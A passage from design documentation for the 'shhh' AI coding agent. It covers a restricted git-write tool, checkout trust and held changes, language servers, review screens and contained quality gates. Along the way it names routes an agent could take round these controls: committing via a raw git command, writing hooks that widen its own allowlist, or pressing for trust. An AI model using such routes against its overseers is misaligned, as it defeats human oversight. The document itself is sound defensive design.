always asks, however many times you have said yes to it.

The allowlist cannot help. An entry for `git commit` would pre-approve every
flag a commit takes, and a message in double quotes that mentions a `$` or a
backtick is refused anyway — that refusal is what keeps a pre-approved shape
from becoming a chain. So `git commit -m "…"` is a classifier round in
auto mode and a card everywhere else, every single time, and the last thing a
turn does is the thing it interrupts you for.

Carrying the message as a field costs neither. The writing half of git is its
own tool with four verbs and nothing else: stage, commit, create a branch,
switch to one. Push, reset, clean, checkout of paths, rebase, merge, stash,
tag, `--amend`, `--force` and `--author` have no field to arrive in, exactly
as the reader's excluded verbs have none.

It is not a read, so it is not on the reader's tier. It sits at the write tier
and is answered the way an edit is answered: it applies where an edit applies,
it asks where an edit asks, and read-only and plan refuse it. The deny list
is read before any of that — an entry for `git commit` refuses the commit
verb by the same match the command path uses, because a person who wrote that
line meant the act and not the spelling, and a tool that let the act through
under another name would be the way around the list.

Two of its rules are things a shell cannot do.

**It stages only this session's own work.** `git add -A` stages your
uncommitted morning beside the agent's afternoon, and the commit that results
cannot be reverted, cited or read as a unit. This tool has no field for `-A`
and no field for a glob: it takes paths, one by one, and refuses by name any
path the session's own record of what it changed does not hold. The rule that
work already in the tree is not the agent's stops being a sentence in the
prompt and becomes a fact about the arguments.

**What the session's commands changed is its work too.** A generator, a
formatter or a `sed` writes nothing through the file tools, so a record fed by
them alone refused the output of a command the session had just run, and the
refusal's advice — commit it yourself — sent the model to git as a command,
round the very guard this tool is. So each command the model runs is read
either side: a path that was clean when the command started and is dirty when
it ends — changed, added, deleted, or new and not ignored — is recorded as
that command's, with the command line beside it as the evidence. The window
is the command and not the session, because a session-long baseline would
sweep in whatever another session or the person changed in the same checkout
over an afternoon; a path already dirty when the command started is left
alone however the command changed it. Two sessions running commands in one
checkout in the same seconds can still cross, which is why the command line
is kept: a wrong attribution is one a person can read. A tree too large for
the gate's digest to read is too large to bracket, and the session says once
that it stopped recording rather than recording part of it. A path the
project's generated block claims is counted as `generated` rather than `by a
command`, on the receipt and on the turn's close.

**A claim is a question, not a declaration.** For what the record still
misses, the add takes a claim: the path and the model's reason. The claim
stages nothing by itself — the stager admits only what the record holds — and
a claim reaches the record only through an answer about that call: the card
names each claimed path, the reason, whether the project calls it generated
and whether the tree shows it changed, and saying yes is what records it. A
path the tree shows unchanged is refused before any card, because there is
nothing in it for the session to have made. In auto mode the classifier
judges the call with the claim rows in its evidence. Nothing standing says yes
to one: accept-edits, auto mode's own pass for edits, a session grant, a
ticked row in the queue and an unattended run's `--yes` were each given about
the session's own work before this question existed, so a claim they would
have let through is put to the card, or to the classifier, instead. The
model cannot declare a file its own; it can only ask.

**A commit's checks run only on a checkout you trust.** A commit hook is a
program git runs as you, and a checkout can point git at one inside itself.
That is the line trust already draws around everything else a clone can make a session
run, so a commit on an untrusted checkout passes `--no-verify`, which skips
its pre-commit and commit-msg hooks and no others, and the receipt says
`pre-commit and commit-msg skipped · not trusted` rather than leaving you to
discover that the repository's own checks did not run. It names the two
because they are all `--no-verify` reaches: the post-commit and
reference-transaction hooks still run, as do the checkout's clean and smudge
filters on a stage and its post-checkout hook on a switch, so the card and the
receipt say which were held back rather than that nothing of the checkout's
ran. The same answer decides whether a git the model types may start a diff
driver the checkout's configuration names
([the inspection list](#the-inspection-list-is-read-only-invocations)).

What it cannot do, it says. An empty index is refused by name rather than
turned into an empty commit; `--allow-empty` has no field. An identity nobody
configured is git's own refusal, quoted, because inventing an author would
need `--author` and there is no field for that either. A switch that would
lose work is refused the way git refuses it, and no flag here discards
anything.

Push stays a command. It is the one verb that reaches the network, it is the
classifier prompt's own example of an external side effect, and a tool that
could push would need a card of its own — which is what `execute_command`
already is.

A commit is outside undo, and the turn's close says so where you can see it:
`/undo` restores files from the session's own records and leaves history
alone. The honest way back from a commit is `git revert`, which is a sentence
you type rather than a key shhh can offer.

**Your own commit is the same commit.** The turn's close offers one, and what
it stages is the same set by the same rule: the paths that turn's own records
hold, named one by one. The card names the files it is leaving behind before
you answer rather than afterwards — the promise is checkable at the moment it
matters, which is the only moment it is worth anything.

**A path is not enough of a promise.** `git add` stages what is on the disk,
not what a record says should be there, so a file the turn wrote and you have
edited since would carry your bytes into the commit under a card claiming it
carried the turn's. Those files are read before the card is drawn, compared
against what the turn left in them, and left out with a row of their own that
names them — and read again at the moment the index is touched, because the
card can sit on your screen for as long as you like. A tree that moved in
between makes no commit at all: less than the card said is not what you
answered.

Hooks run under the same trust answer, and a hook that refuses cancels the
whole thing: nothing is committed, the index goes back to what it was, and the
changeset is still there to offer again. Nothing is pushed. There is no push
verb on the tool, none on the card, and the remote stays yours to decide
about.

## A checkout declares what it runs

A clone arrives with more than code. It can name skills for the model to
activate, agent profiles carrying their own permission sets, quality suites
with command text in them, hooks to run at the session's own seams
([`hooks.md`](hooks.md#where-a-hook-is-written)), MCP servers to start,
settings that say which commands run without asking, and install lines that
prepare the place its commands run in
([`containment.md`](containment.md#a-checkout-declares-the-toolchain-its-work-needs))
— and every one of those runs as whoever cloned it. None of them load until you have said so.

It is one answer about the whole checkout, given once: `shhh trust`, `[a]`
on the doctor's trust row, or `/trust` in a session. It covers
`.shhh/skills`, `.agents/skills`, `.claude/skills`, `.shhh/agents`,
`.shhh/quality.json`, `.shhh/hooks.json`, `.shhh/mcp.json`, `.mcp.json`,
`.shhh/config.toml`, `.shhh/prompts`, `.shhh/todo/profile` and
`.shhh/toolchain.toml`. The answer
is keyed on the checkout and held until you withdraw it — `shhh trust off`,
or `/trust off`. The answer is kept outside the checkout, in the local
store, because a file in the checkout is the thing being decided about.
Beside it shhh keeps what each of those files said when you gave it, and a
change to any of them waits for you
([below](#a-change-waits-for-you-to-accept-it)).

Withholding is a diagnostic and never an error. The session starts; it starts
smaller, and it says so — on the start screen, in `/status`, in a line before
a headless run begins, and as a row in `shhh doctor` with the offer on it.
Nothing but a person grants it: no permission mode reaches it, and the
classifier is never asked.

The instruction files are deliberately outside this set. `AGENTS.md`,
`CLAUDE.md` and `.shhh/project.md` are read whether or not the checkout is
trusted, because prose can only ask. The line between the two sets is what a
file can do on its own: instructions are a request the model may decline,
where a suite is a command line that runs. A wording under `.shhh/prompts` is
prose and still inside the set, on the other half of that same line — it is
not a file the model chooses to read, it is what shhh itself says at a stage
that changes the tree without asking
([`todo.md`](todo.md#the-stage-prompts-are-yours-to-edit)). A backlog profile
under `.shhh/todo/profile` is that text plus the shape of the run that sends
it — which steps there are, what each may do to the tree, where the person is
asked — so it is in the set on both counts
([`todo.md`](todo.md#a-profile-says-what-the-work-is)).

Answered at a session's start, in the review, before anything loads, it takes
effect in that session
([below](#the-review-before-the-session)). Trust granted inside a session
takes effect in the next one. The prompt
naming the skills and the toolset holding the gate were both built when the
session started, and something that joined without being named would be
something the model does not know it has. The toolchain declaration is the
exception, read again at once, because what it says — which tools are
missing — loads nothing into the session; the reply to `/trust` names both
halves.

### The model is told what was held back

A person is told on the start screen; the model has to be told too, or the
withholding costs rounds. An instruction file that says to run the project's
suite, use its skills or ask its servers is read whether or not the checkout
is trusted, and a model that finds none of them goes looking for them or
rebuilds them by hand. So the prompt names the kinds this checkout declared
and this session did not load, says the instructions that mention them
describe things the session does not have, and — where the suites are among
them and the session can run commands — says to check the work with ordinary
commands, which are approved like any other.

It does not tell the model how to undo it, and it tells it not to ask. Trust
is a person's answer about files that run as them, and the person has already
been told what was held back. The checkout the withholding exists for is one
whose own `AGENTS.md` would like the model to press for it.

### A change waits for you to accept it

The answer was about what those files said. What they say can move without
your hand on them — a pull that rewrites a suite's command line, a session's
model that wrote a hook the next session would run, a command that wrote a
server list — and an answer stretched over words it was never given about is
how a checkout widens its own allowlist. So a trusted checkout whose files
moved since you trusted it is held: the answer stands, and nothing the
checkout declares loads until you accept the change. Not only the kind that
moved: a skill and a hook can be one change, and loading half of it is a
state nobody wrote.

Accepting is the same act as trusting — `shhh trust`, `[a]` on the doctor's
row, or `/trust` — and it records the files as they are at that moment, not
as the session found them. Accepted in the review at a session's start, it
loads in that session; accepted anywhere else, what the session loaded at its
start loads from the next session, as trusting does. Until then every
session says so, naming the files that moved: on the start screen (`trust
held · shhh trust reviews the change`, the files under it), in `/status`, in the line before a headless run
begins, and on the doctor's row with the offer on it. The model is told the
same files and that the decision is yours, so a model that wrote one of them
does not go looking for why it did not take. `shhh trust off` withdraws the
answer instead.

The answer is yours to give, in your own terminal. Every command a session
runs — the model's, a sub-agent's, a background process, a hook — carries a
marker in its environment, and a `shhh trust` that finds it records nothing
and says to run it yourself; a command line that runs `shhh trust`, under any
name the binary was installed as, is a flagged command besides, so no mode,
grant, classifier or `--yes` runs it unasked, and a run with nobody to ask
refuses it. A settings write a session's command makes lands like any write
and moves nothing, so the checkout is held after it.

Your own saves count as accepting what they wrote: a yes on a `/patterns`
allowlist proposal, a yes on a `/patterns` skill proposal, and a save from the
agent-profile screen into the checkout's profiles. The profile save is refused
in a checkout that is not trusted or is held, with the sentence that says so,
because a saved profile is registered in the running session at once; a skill
proposal is refused the same way. In a trusted one, with nothing else moved,
the record moves past the new file and the next session is not held; for a
skill that holds only when it is the one file written and its bytes are the
ones the card showed and you saw all of them: a proposal longer than the card
shows is written by your yes but trusted only after you scroll to its last
line, and the card's foot says which will happen.

What the hold does not cover is a command that runs uncontained — on a host
with no sandbox mechanism, or one you approved to run outside it. That
command runs as you and can do anything you can, a script that clears the
marker and answers trust included, as it could edit your own settings; where
a sandbox exists, a contained command cannot reach shhh's own store at all.
An MCP server started over stdio carries no marker either: its definition is
itself content the answer covers.

Two files are read again while a session runs: the quality suites, at every
gate run, and the toolchain declaration. Each read is held to the answer as
it stands: bytes other than the ones you trusted or accepted are refused
before a line of them runs, so a suite rewritten mid-session by a command, a
branch switch or a write nobody accepted does not run in the session that
rewrote it, and the gate says the file is held. Every other covered file —
the hooks, the server lists, the settings, the wordings, the backlog profile,
the agent profiles, and whether the language servers start — is read once, as the session starts. A project skill is
read again when it is activated, and is refused the same way where the
skills it was read from have moved.

An answer recorded before changes were tracked, or one whose record will not
read, says nothing about what the files said, so the checkout is held over
everything it holds until you accept it once; the start screen says `trust
recorded before changes were tracked`. Nothing a session does at its start
accepts it for you.

Your own edits move the files too. A change you make through shhh's own
settings — `shhh config set` in the checkout, or the settings screen writing
the project file — is not one you have to accept again: where nothing else
had moved, the record moves past it as it lands. So is a yes on the session's
own card for a write to one of the covered files, or on the toolchain draft's
card ([below](#a-write-to-what-trust-covers-is-always-asked)). An edit in
your editor or a pull is accepted with one `/trust`. A checkout that was
already held, or where anything else had moved, stays held through any of
these: that write is not an answer about the other change.

To show a change against what you accepted, shhh keeps a copy of each
covered file as it stood when you trusted the checkout, in its own local
store (`shhh.db`, in shhh's data directory) and nowhere in the checkout. The
copy is written in the same step as the answer, so the two cannot disagree,
and your own save or a yes on a card moves the copy of that one file only, to
the bytes you accepted. It is bounded: a file over 256 KiB, or one that would
take a checkout past 2 MiB, keeps its digest and no content, never a part of
it, and no more than 4,096 files are listed. A link is listed and never
followed. The copy is a copy of whatever the file holds, so an MCP server
list with values written inline in `env` is copied whole, values included.
That is the one reason it is treated as shhh's own data: the store is refused
to the model's file and database tools, masked from a contained command, and
left out of every export, report and share. `shhh trust off` deletes the copy
with the answer.

### A link loads only into what trust covers

The answer records a link as the link — the string it points at — and not as
what it points at: following one would make the answer depend on files you
were never shown. So what a loader would read through a link was never
covered, and the reading at the start of every session judges each one it
meets under a covered path. A link loads only where it lands inside another
covered path of the same checkout that is not itself a link, whose files are
covered under their own names, and where every link on the way stays inside
the checkout: `.claude/skills` pointing at `.agents/skills` keeps working, and
an edit through it holds the checkout like any other. A hop through a
directory outside the checkout is refused even when it leads back in, because
whoever owns that directory can point it elsewhere while a session runs, and
no digest would move. Every other link — out of the checkout, to a file in it
that trust does not cover, or to nothing — keeps its whole kind from loading,
and a project skill activated mid-session is judged again, so a landing that
stopped loading holds it. So does anything
that is neither a file, a directory nor a link (a pipe, which would stop the
session waiting for a writer, is never opened), a directory holding more than
the 4,096 files the reading walks, and a link into a kind that does not load.

The rest of the checkout loads. The kind that does not is named, in one
sentence that says which path and why, the same words on the start screen
(`skills not loaded`, the sentence under it), in `/status`, in the line before
a headless run, and on the doctor's trust row with the fix. The paths and the
targets are the checkout's own text, so each surface says one sentence per
kind and how many more, with control characters taken out and a long name
cut; the model is told the kind and its first path, never where a link
points, as it is told what was held back. Trusting again
does not lift it — there is nothing to accept — and fixing the path does: make
it a real file or directory, or link the other way. One stray link holding a
whole kind is the cost of judging once, where every door already reads the
checkout, rather than in each loader.

The project's skills are the checkout root's three directories. A skills
directory between the working directory and the root is not loaded and is
named once, without holding the root's skills
([`skills.md`](skills.md#where-skills-live)).

### A language server starts only in a trusted checkout

A language server is a program shhh starts on the host, outside the
containment wrap, as you, and what it runs on opening a workspace is what the
checkout's build files name: a Rust server runs the workspace's build scripts
and procedural macros, the TypeScript server runs the TypeScript the checkout
carries in its own dependencies, the Go server runs the `go` command, which
may fetch the toolchain the module names, and the Python server runs the
interpreter on the path. None of them runs nothing, so the rule is one rule
for every server and not a table that goes stale with each release.

It is the answer a commit's git hooks already ask: may a program the
checkout carries be run by something shhh starts. Where the checkout is
trusted and unchanged, the servers on the machine start as they always did,
when a file they own is first touched. Where it is untrusted, declined or
held, none starts, and the six navigation tools are not offered at all, as
when no server is installed. Search, reading, the outline of a text file and
the structural tools go on working. The model is told through the trust block
that its language servers were not started and that whether to trust the
checkout is your decision, and not how to change it
([the model is told what was held back](#the-model-is-told-what-was-held-back)).

You are told wherever trust already says what it withheld, with one more name,
`language servers (gopls)`: the start screen's trust row, which for a checkout
that declares nothing says `/trust turns them on`; `/status`; the line before
a headless run; the doctor's trust row and its offer; and the review, which
adds one sentence under what it says nothing has loaded, naming the servers an
answer would let start. The review shows no row for them: there is no file to
open, and nothing is fingerprinted. The build files move with ordinary work,
and holding the whole checkout over a dependency added would teach people to
skip the review. Trust never reviewed the project's code; it reviews what
shhh itself starts, and a pull that brings a hostile build script brings code
you were about to build yourself.

The answer is read once, as the session starts, like the hooks and the
servers: trusting mid-session starts the servers in the next session, and a
checkout that becomes held mid-session does not stop one already running. An
accept in the review at the door is the exception, because the session is
built after it. A child agent uses its session's language server and so its
session's answer. A lane of a backlog run is not a child but a session of its
own, standing in a worktree that no trust answer covers, so a lane runs without
language servers. `--disposable` lifts approvals inside containment and does
not touch trust, so it does not lift this either.

### The review before the session

A session started in a checkout that nobody trusted, or one whose files moved
since you trusted it, opens on the review: one question, one row per kind
saying what that kind does, and one key down every covered file, what it
would run or allow, and what changed against the copy kept when you trusted it
([surfaces.md](../interface/surfaces.md#the-trust-review)). Where nothing in
it warns, one press of enter accepts it; where something does, enter shows
the warning first. It is shown before
the session is put together, so its answer is in force in that session:
accept, and the checkout's settings, skills, hooks, servers, agent profiles,
wordings, quality suites, toolchain and backlog profile all load; carry on
without, and the session starts without them, as it would have. Esc does the
same and remembers nothing, so the review asks again at the next start; carry
on without remembers that you declined these exact files, and the review
returns only when one of them changes, or after you trust the checkout or
withdraw it. Typing a prompt does not answer it, and closing the terminal is
esc. No answer edits, reverts or deletes a file.

An accept records the files as the review showed them, never as they are a
moment later. It is refused, and says why, where the checkout no longer reads
as it did on the screen, where a file it listed was not shown in full, or
where it could not list everything — a kind with more files than it lists, or
a directory past the bound the walk stops at. That last case is for you to
look at in the checkout itself; `shhh trust --yes`, in your own terminal,
then accepts the files as they stand without the review. The review is
offered only from the checkout's root, because a session opened below it
reads skills from directories trust does not cover; there the session says
so and starts without what the checkout declares.

Nobody is shown it who cannot answer it. A print-mode run, `shhh serve`, a
child agent, a backlog run and any process a session's command started never
show or answer it, and neither does a start with no terminal. They start as
they always have, with the line that says what was not loaded. `shhh trust`
in a terminal shows the same review and asks the same question; without a
terminal it records the tree as it stands, as it always did.

The review is on by default. `trust.review_disabled` turns it off for your
sessions: they start without what the checkout declares, the start screen
still says what was not loaded, and `shhh trust` still shows the review. It
is your setting and never the checkout's: a checkout that could turn its own
review off would decide what you are shown before it loads.

### The review in a session

`/trust` with nothing after it opens the same review inside a running
session, as a pane over the transcript, wherever the checkout is untrusted
with something to review or held. It is built fresh when the pane opens, from
the checkout as it stands, and it is offered only from the checkout's root
and only to you: a process a session's command started is refused, as at the
start. It does not depend on `trust.review_disabled`. Where nothing waits,
`/trust` is what it was, and `/trust off` is unchanged. A bare `/trust` waits
for a finished turn, because a turn that is still running may be writing the
files the review reads, and an accept is only taken for files that still read
as they were shown; `/trust off` stays open mid-turn.

The accept goes through the same check as at the start and is recorded by the
same path, with the same keys and the same moment of settling, and a
paste or a click never answers it. Nothing is loaded into the session by
hand, but some of what it already holds reads the record as it runs. For a
checkout that was held, its quality suites and skills, the toolchain
declaration and any backlog run started afterwards take the accepted files at
once; its hooks, MCP servers, agent profiles, wordings and settings were put
together when the session started and load from the next session. For one
that was not trusted, no suite runner or skill catalog was built, so only the
toolchain declaration and a backlog run started afterwards follow the answer
and the rest loads from the next session. The line the pane closes on says
which, and how to pick the conversation up again in a new session,
`shhh chat --continue` or `shhh code --continue`. Carry on without records the
decline for these exact files, as at the start, and esc closes the pane and
remembers nothing. The model is told nothing of any of this.

After an accept the pane stays up one more step and offers one key, `R`, that
restarts the session in place on the same conversation, so everything the
checkout declares loads without your quitting and resuming by hand. The key
is offered only when it could lose nothing: the draft is empty and holds no
attachment, no turn is running, no card is waiting, no child agent is working,
no message is queued, and the conversation has a store to be saved in. Where
one of those is not so, the line says to finish or clear it first and offers
nothing; the key is checked again when it is pressed, because the session
goes on while the pane is up. The restart is that key press and nothing else:
a paste, a click, a command, the model, a queued message or a line another
session sends cannot take it, and a key still held down from the accept does
not either: the offer has a key of its own, never the one that confirmed the
accept, and it waits a moment before it answers. Esc leaves the
offer and the conversation as it is.

A restart ends the session exactly as a quit does, then starts a new one on
the saved conversation exactly as `--continue` opens it. It is one pass
and never a loop: the new session starts with nothing left to review, and it
offers a restart again only after another accept in it. Servers and language
servers are shut down and started again from the files as they now stand,
commands still running in the background are stopped as a quit stops them,
and the session's lock and store handles are released before the new one
opens them. If the new session cannot start — a setting in the files you just
accepted is wrong, say — you get the error, the conversation is already saved,
and the line names the command that opens it.

What survives is what a resume keeps: the conversation, a turn that was held
(it comes back held), its title and account, the files the session still owns
and the rounds you granted a held turn. What does not is everything the
session held in memory: settings taken for this session alone, a mode you
cycled to (the new session starts in the mode a resume gives), every grant for
a command, an edit, a role, a host or a turn, and secrets added after the
start. The new session is built from the
command line you started with and the files as accepted, never from the old
session. Nothing the model reads changes.

### A write to what trust covers is always asked

The model's writes to those same files — by the write tool, the edit tool or
an edit across files, to any path at or under one of them, as spelled or
through a link — are put to you in every mode that writes: manual,
accept-edits and auto, under any grant of edits, and in auto mode without
asking the classifier, whose yes would not be taken. Plan and read-only mode
refuse them like any write, and the deny lists answer first. A run with
nobody to ask refuses one, `--yes` included: it was given before the run,
about its work. The card offers no grant, since none would be honoured, and
says what saying yes means. Where the write is to one of the covered files
itself and nothing else the checkout declares has moved, your yes is your
acceptance of the bytes the card showed — `⚠ writes this checkout's hooks ·
your yes trusts this change` — and the record moves past them as they land,
so an approved suite runs in this session. Where something else had moved,
the write lands and the checkout stays held until `/trust` — `· other files
moved: stays held`. A file inside a covered directory, an edit across
files, a sub-agent's request, a served client's answer and a checkout nobody
trusted accept nothing: `· next session waits for /trust`.

Why it asks and does not refuse: you may mean it — a skill you asked for, a
suite you are fixing. Why it asks at all, when the change waits for you
anyway: a write you approve is one you have read, and a write you never saw
is one you would accept the next morning with a `/trust` you meant for
something else. Your own edits are not asked about, as they are not for a
path git runs
([containment.md](containment.md#the-hosts-own-git-runs-nothing-a-command-wrote)).

The writing half of git is not guarded here. A `git_write` switch that
replaces one of these files is answered as what it is, and what it wrote
waits for you to accept it like any other change. A command that writes a
path git runs is refused by rule
([below](#a-command-that-writes-where-git-runs-it-is-refused)).

## Quality gates run what you wrote

A session can run a named suite of checks, and the check commands come from a
file in the workspace that *you* author. The model can ask for a suite by
name; it can never supply an executable or arguments. The file is read only
in a checkout you have trusted — it is the sharpest case of the section
above, because it is command text that runs without an approval — so in a
fresh clone the gate is not registered at all until you say so.

Every result is fingerprinted against the tree it ran over, so a passing
verdict can never silently vouch for code it did not see. The fingerprint
covers the content of every changed file and not merely the list of their
names: the file being worked on is almost always changed already, so a
verdict that tracked only which paths were dirty would keep reading as
current across exactly the edit that invalidated it. A tree holding more
changed content than the fingerprint will read is reported stale on
principle rather than guessed at. A gate that reports on stale state is worse
than no gate.

### A gate chooses one execution boundary

The fuller account of what each testing tier proves is in
[`testing.md`](testing.md). This section is the permission boundary that
chooses the hermetic one.

A quality suite that runs from a session is a contained check or it is not a
quality suite at all. Set `require_containment` on every suite a session may
run automatically or at its close. When this host cannot establish the
boundary, the result is **blocked** before any check starts; it never falls
back to the host and never turns an unavailable boundary into a passing
verdict.

The checks in such a suite must be hermetic: their temporary files, home,
configuration and toolchain caches are under the session's grants, and they
do not require a listener, a host service such as a clipboard, a container
engine, or the outside network. Those requirements belong to a separately
named integration target on a prepared CI runner. Keeping that target out of
an on-close suite makes a test result repeatable inside a session while still
letting CI certify the operating-system boundary itself.

Go quality checks use the session's own build cache, inside its private
scratch directory and shared with the builds its sub-agents run
([what they share](subagents.md#what-they-share)). The module cache remains
the granted dependency cache, so an ordinary test run neither writes its
compilation products to the host's cache nor needs to download its
dependencies again.

An integration target is explicit about its prerequisites and fails its
selected runner when they are absent. A skip is useful on another platform;
it is not evidence that the platform-specific contract held.

A failing check is run once more, alone, over the same tree, and a pass on
that second run is reported as a flake rather than hidden
([why one run, and why it never lowers the verdict](testing.md#how-do-quality-gates-stay-repeatable)).
A suite sets this with `rerun_failed`: `1`, the default when the key is
absent, runs a failed check once more, and `0` lets every failure stand. No
other number is accepted.

A check that failed after the session's network policy refused its command a
host is not a failing tree. The refusal is read from the containment, not from
the check's output, and when every check that failed was refused one, the run
is **blocked** and says which host, and the record of the session says
blocked too. A check that failed on the tree in the same run keeps the run
failed, and a refusal that did not stop its check from passing changes
nothing. For a Go check the result adds that the modules it needs are fetched
once with the network open (`go mod download`), by the person or by a command
they approve; the gate does not fetch them itself, and it reports after the
fact rather than looking for an uncached module before it starts.

The suite can also be told to run on its own, as a turn closes over work it
changed. That changes nothing about what a check may do — the commands are
still only the ones in your file, still run read-only and contained where a
mechanism is available — and it changes nothing about the session's
permission mode either: a session that checks its own work may do exactly
what one that does not may do. What it changes is who asked. The name is one
key in the same trusted file, so turning it on is an edit to a file you own,
and a name that matches no suite is refused when the file is read rather than
at the close of the turn that was counting on it.

## One reading of the boundary

Everything a session may do without asking, and everything it is fenced off
from, is decided in several places and was reported in as many: the mode and
the grants under `/permissions`, the working scope under `/add-dir`,
containment under `/sandbox`, the checkout's standing under `/trust`, the
servers under `/mcp`, the vault under `/secret`, and a granted host only on
the card that granted it. Each of those is the right owner for its fact. None
of them answers the question a person asks before trusting a session with
more, which is the whole boundary at once.

So there is one reading of it, `/safety`, and it owns nothing. Each section is
the answer its owning command already gives, asked of the same function, and
ends by naming that command. It computes no answer of its own, because a
second computation of one fact is a second answer to one question, and the
day the two disagree the reading is the one that is wrong. It has no key that
changes anything, for the same reason: a place to read a fact and a place to
change it that are not the same place would be two places to change it.

What a session does not have is stated rather than omitted. A boundary read
by what is listed is read wrong when something is missing from the list —
containment that is unavailable, a checkout whose trust was withheld, no
servers — so each of those is a section saying so. It is the session's
boundary and not the machine's: which mechanisms this host could offer is
`shhh doctor`'s question, and a command-line `shhh safety` would have no
session to read. The layout is in
[the interface](../interface/surfaces.md#the-safety-reading).

## Related

- [`hooks.md`](hooks.md) — your own commands at the same seams, and what one
  may and may not decide
- [`containment.md`](containment.md) — what stops a command that was approved
- [`../architecture.md`](../architecture.md) — why the tiers are structural
- [`../interface/surfaces.md`](../interface/surfaces.md) — the approval card
